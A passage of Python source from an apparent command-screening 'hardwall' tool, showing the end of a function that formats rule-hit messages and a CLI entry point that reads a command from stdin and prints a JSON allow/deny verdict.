        # 弹窗里只有规则号、没有"命中什么"(用户实报"有些权限弹窗没有命中信息")。
        _show = _hint if _hint and not _hint.startswith("<") else "安装命令"
        return r, s, _h14_msg(_hint) + ("(命中: %s)" % _show)
    if r == "P3":
        base = _MSGS.get("P3", "")
        pre = (base.split("--allow-write '")[0] + "--allow-write '") if "--allow-write '" in base else base
        tgt = _h12_target(c)
        return r, s, pre + tgt + "'" + ("(命中目标: %s)" % tgt if tgt else "")
    base = _MSGS.get(r, "")
    f = _frag(r, c)
    return r, s, (base + ("(命中: %s)" % f[:80] if f else ""))


def cmd_json(argv):
    """CLI seam：从 stdin 读命令，输出 JSON {rule,soft,msg,deny}，供 bash 硬墙前端调用。"""
    import sys
    auto = "--auto" in argv
    c = sys.stdin.read().rstrip("\n")
    r, s, m = detail(c, auto)
    sys.stdout.write(json.dumps({"rule": r, "soft": s, "msg": m, "deny": bool(r)}, ensure_ascii=False) + "\n")
    return 0


def main(argv):
    """py_run 入口：`python3 _run.py hardwall json [--auto]`（stdin=命令）。"""
    import sys
    if "json" in argv or "--json" in argv:
        return cmd_json(argv)
    for ln in sys.stdin:
        print("%s\t%s" % rule(ln.rstrip("\n")))
    return 0


if __name__ == "__main__":
    import sys
    raise SystemExit(main(sys.argv[1:]))